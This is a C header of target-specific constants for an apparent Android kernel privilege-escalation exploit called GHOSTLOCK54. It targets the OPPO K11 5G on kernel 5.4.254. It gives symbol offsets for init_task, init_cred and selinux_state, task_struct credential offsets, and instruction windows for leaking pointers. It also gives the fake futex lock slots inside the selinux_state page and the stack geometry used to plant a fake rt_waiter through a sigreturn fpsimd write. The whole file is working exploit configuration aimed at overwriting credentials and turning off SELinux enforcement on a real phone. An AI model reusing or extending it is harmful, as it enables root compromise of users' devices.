/* kernel_offsets.h - 所有随内核构建变化的偏移（换内核只改这一个文件）
 *
 * 目标内核: 5.4.254-qgki-g0be4cd886d85
 *           OPPO K11 5G / PJC110 / sm7325 / ColorOS 15 (Android 15)
 * 来源:     PJC110_15.0.0.2001(CN01)/boot.img -> ARM64 Image -> vmlinux-to-elf
 *
 * 推导方法:
 *   1. boot.img v3 header -> kernel (偏移 4096, 长度 0x2f39200, 原始 ARM64 Image)
 *   2. vmlinux-to-elf 恢复符号 (kallsyms, 194970 个) -> vmlinux_k11.elf
 *   3. 符号偏移 = nm 地址 - LINK_TEXT(0xffffffc010080000)
 *   4. 结构体偏移用反汇编确认:
 *        task->cred       : __arm64_sys_getuid  ldr x8,[task,#0x808]; ldr w8,[cred,#4]
 *        task->real_cred  : commit_creds        [task+0x800]/[task+0x808] 同时改写
 *        task->seccomp    : __secure_computing  ldr w9,[task,#0x8d0]
 *        selinux enforcing: sel_read_enforce    ldrb w3,[fsi->state,#1]   (disabled 在 +0)
 *   5. leak 窗口: 反汇编 task_state / futex_wait_requeue_pi / sel_read_enforce,
 *      取寄存器仍持有目标指针且 sp 不变的指令区间
 *   6. futex fake lock 窗口: selinux_state 独占一页 (0x1000),
 *      紧邻 empty_zero_page, 页内 +0xa00..+0xf00 未被任何符号占用
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_H
#define GHOSTLOCK54_KERNEL_OFFSETS_H

#include <stdint.h>

/* ---------------- 1. 目标内核标识 ---------------- */
#define KERNEL_VERSION_STR "5.4.254-qgki-g0be4cd886d85"

/* ---------------- 2. 链接地址 / KASLR ---------------- */
#define LINK_TEXT              UINT64_C(0xffffffc010080000)
#define TEXT_BASE_ALIGN_MASK   UINT64_C(0x1fffff)  /* text base 2MB 对齐掩码 */
#define TEXT_BASE_OFFSET       UINT64_C(0x80000)   /* Image text_offset */

/* ---------------- 3. 符号偏移（相对 _text） ---------------- */
#define OFF_INIT_TASK              UINT64_C(0x2cb4ac0)  /* init_task */
#define OFF_INIT_CRED              UINT64_C(0x2cc18b0)  /* init_cred */
#define OFF_SELINUX_STATE          UINT64_C(0x2f3a000)  /* selinux_state */
#define OFF_LOG_BUF                UINT64_C(0x2f511bc)  /* __log_buf */
#define OFF_TASK_STATE             UINT64_C(0x5d1db4)   /* task_state (函数) */
#define OFF_FUTEX_WAIT_REQUEUE_PI  UINT64_C(0x358d00)   /* futex_wait_requeue_pi */
#define OFF_SEL_READ_ENFORCE       UINT64_C(0x7675b0)   /* sel_read_enforce$031334d5... */
#define OFF_KALLSYMS_LOOKUP_NAME   UINT64_C(0x36a000)   /* kallsyms_lookup_name */

/* ---------------- 4. 结构体偏移 ---------------- */
#define TASK_REAL_CRED_OFF         UINT64_C(0x800)  /* task_struct->real_cred */
#define TASK_CRED_OFF              UINT64_C(0x808)  /* task_struct->cred */
#define CRED_UID_OFF               UINT64_C(0x04)   /* cred->uid (gid 紧随 +0x08) */
#define LOG_BUF_ALIGN_MASK         UINT64_C(0xffff) /* __log_buf 64K 对齐掩码 */

/* selinux_state 页内用于伪造结构的偏移（整页仅 selinux_state 一个符号） */
#define SELINUX_GHOST_TASK_OFF     UINT64_C(0x20)   /* 伪造 task 指针位置 */
#define SELINUX_FAKE_LOCK_OFF      UINT64_C(0xa00)  /* 首个 fake lock 位置 */

/* ---------------- 5. futex fake lock 窗口（selinux_state + N） ---------------- */
#define FUTEX_FAKE_LOCK_WINDOWS { \
    0xa80, 0xb00, 0xb80, 0xc00, 0xc80, \
    0xd00, 0xd80, 0xe00, 0xe80, 0xf00, \
}

/* ---------------- 6. leak 代码窗口（相对函数起始） ----------------
 * task_state (0x10651db4, 长 0x41c):
 *   +0x24  mov x26, x3          <- <= 用 x3，其后用 x26 作为 task 指针
 *   +0x328 adrp x26, ...        <- x26 被复用，WIN_END 必须 <= +0x32c
 *   +0x88  bl get_task_cred
 *   +0x90  mov x20, x0          <- x20 = cred，之后 +0x94 起可用
 *   +0x3e0 ldp x20, x19, [sp,#96] <- x20 恢复，WIN_END <= +0x3e4
 * futex_wait_requeue_pi (0x103d8d00, 长 0x580):
 *   +0x00  sub sp, sp, #0x1a0   <- sp 固定 = syscall_fn_sp - 0x230
 *   +0x354 add sp, sp, #0x1a0   <- 出栈开始，窗口必须 < +0x354
 *   rt_waiter 局部变量在 sp+0x98（rt_mutex_init_waiter(&sp[0x98])）
 * sel_read_enforce (0x107e75b0, 长 0xa8):
 *   +0x54  ldr x8, [x8, #128]   <- x8 = fsi->state = selinux_state (页对齐)
 *   +0x58  ldrb w3, [x8, #1]    <- enforcing 在 selinux_state+1
 *   +0x5c  bl scnprintf
 */
#define LEAK_TASK_WIN_END          UINT64_C(0x32c)
#define LEAK_TASK_REG_SPLIT        UINT64_C(0x24)
#define LEAK_CRED_WIN_START        UINT64_C(0x94)
#define LEAK_CRED_WIN_END          UINT64_C(0x3e4)
#define LEAK_WAITER_WIN_START      UINT64_C(0x80)
#define LEAK_WAITER_WIN_END        UINT64_C(0x354)
#define LEAK_WAITER_SP_OFF         UINT64_C(0x230)  /* sampled sp + 0x230 = syscall fn 入口 sp */
#define LEAK_SELINUX_WIN_START     UINT64_C(0x54)
#define LEAK_SELINUX_WIN_END       UINT64_C(0x5c)
#define LEAK_PAGE_MASK             UINT64_C(0xfff)

/* ---------------- 7. waiter / 信号帧几何 ----------------
 * 以 syscall 函数入口 sp (leak 得到) 为基准:
 *   futex 侧: __arm64_sys_futex(0x70) + do_futex(0x20) + futex_wait_requeue_pi(0x1a0)
 *             = 0x230；rt_waiter 在 futex 帧内 +0x98
 *             -> rt_waiter = ref - 0x230 + 0x98 = ref - 0x198
 *   sigreturn 侧: __arm64_sys_rt_sigreturn(0x30) + restore_sigframe(0x60)
 *             + restore_fpsimd_context(0x30 压栈 + 0x220 局部 user_fpsimd_state)
 *             = 0x2e0；user_fpsimd_state 帧首即 sp
 *             -> 要落在 ref - 0x198，需写 vregs + (0x2e0 - 0x198) = vregs + 0x148
 *   (两端共用 el0_svc_handler -> el0_svc_common -> oplus_invoke_syscall 前缀，互相抵消)
 */
#define WAITER_FROM_SYSCALL_SP     UINT64_C(0x198)
#define STAMP_VREG_OFF             UINT64_C(0x148)

#endif /* GHOSTLOCK54_KERNEL_OFFSETS_H */
